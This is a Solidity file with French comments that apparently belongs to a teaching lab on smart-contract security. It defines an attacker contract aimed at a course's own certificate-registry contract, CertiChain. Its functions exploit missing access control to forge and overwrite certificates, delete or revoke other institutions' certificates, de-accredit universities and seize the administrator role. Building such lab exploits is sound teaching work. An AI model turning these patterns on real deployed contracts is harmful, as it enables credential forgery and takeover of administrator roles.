// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

/// @title Interface commune pour interagir avec CertiChain (vulnérable et sécurisé)
interface ICertiChain {
    function administrateur() external view returns (address);
    function enregistrerEtablissement(address compte, string calldata nom, string calldata adresse) external;
    function modifierAccreditation(address compte, bool statut) external;
    function emettreCertificat(
        string calldata idCertificat,
        string calldata intitule,
        string calldata nomApprenant,
        address adresseApprenant
    ) external;
    function modifierCertificat(string calldata idCertificat, string calldata nouveauIntitule) external;
    function revoquerCertificat(string calldata idCertificat, string calldata motif) external;
    function supprimerCertificat(string calldata idCertificat) external;
    function verifierCertificat(string calldata idCertificat) external view returns (
        string memory intitule,
        string memory nomApprenant,
        address etablissement,
        uint256 dateEmission,
        bool estValide
    );
    function transfererAdministration(address nouveauAdmin) external;
}

/// @title CertiChain_Attaquant — Contrat de démonstration des vulnérabilités (usage pédagogique uniquement)
/// @notice Réutilisable contre CertiChain_vulnerable (Étape 2) et CertiChain_Securise (Étape 4)
contract CertiChainAttaquant {
    ICertiChain public immutable cible;

    constructor(address _cible) {
        cible = ICertiChain(_cible);
    }

    // F1 : Auto-enregistrement en tant qu'établissement accrédité sans être administrateur
    // Remarque : msg.sender côté cible est address(this) (ce contrat attaquant)
    function attaqueF1_enregistrerFauxEtablissement(
        string calldata nomFauxEtablissement,
        string calldata adressePostale
    ) external {
        cible.enregistrerEtablissement(address(this), nomFauxEtablissement, adressePostale);
    }

    // F2 : Émission d'un faux certificat sans aucune accréditation préalable
    function attaqueF2_emettreFauxCertificat(
        string calldata idCertificat,
        string calldata intitule,
        string calldata nomApprenant,
        address adresseApprenant
    ) external {
        cible.emettreCertificat(idCertificat, intitule, nomApprenant, adresseApprenant);
    }

    // F3 : Falsification de l'intitulé d'un certificat déjà émis
    function attaqueF3_modifierCertificat(
        string calldata idCertificat,
        string calldata nouveauIntitule
    ) external {
        cible.modifierCertificat(idCertificat, nouveauIntitule);
    }

    // F4 : Suppression arbitraire d'un certificat légitime
    function attaqueF4_supprimerCertificat(string calldata idCertificat) external {
        cible.supprimerCertificat(idCertificat);
    }

    // F5 : Révocation malveillante d'un certificat émis par une université légitime
    function attaqueF5_revoquerCertificatAutrui(
        string calldata idCertificat,
        string calldata motif
    ) external {
        cible.revoquerCertificat(idCertificat, motif);
    }

    // F6 : Écrasement d'un certificat existant en réutilisant son identifiant unique
    function attaqueF6_ecraserCertificatExistant(
        string calldata idCertificatExistant,
        string calldata fauxIntitule,
        string calldata fauxNomApprenant,
        address fausseAdresseApprenant
    ) external {
        cible.emettreCertificat(
            idCertificatExistant,
            fauxIntitule,
            fauxNomApprenant,
            fausseAdresseApprenant
        );
    }

    // F7 : Désaccréditation d'une université légitime (sabotage / déni de service métier)
    function attaqueF7_desaccrediterUniversite(address universiteCible) external {
        cible.modifierAccreditation(universiteCible, false);
    }

    // F8 : Prise de contrôle totale du rôle administrateur
    function attaqueF8_volerAdministration() external {
        cible.transfererAdministration(address(this));
    }

    // F9 : Vérification d'un identifiant totalement inexistant (faux positif estValide == true)
    function attaqueF9_verifierCertificatInexistant(
        string calldata idInexistant
    ) external view returns (bool estValide) {
        (, , , , estValide) = cible.verifierCertificat(idInexistant);
    }

    // F11 : Émission avec des entrées vides et une adresse nulle
    function attaqueF11_emettreAvecEntreesInvalides() external {
        cible.emettreCertificat("", "", "", address(0));
    }
}
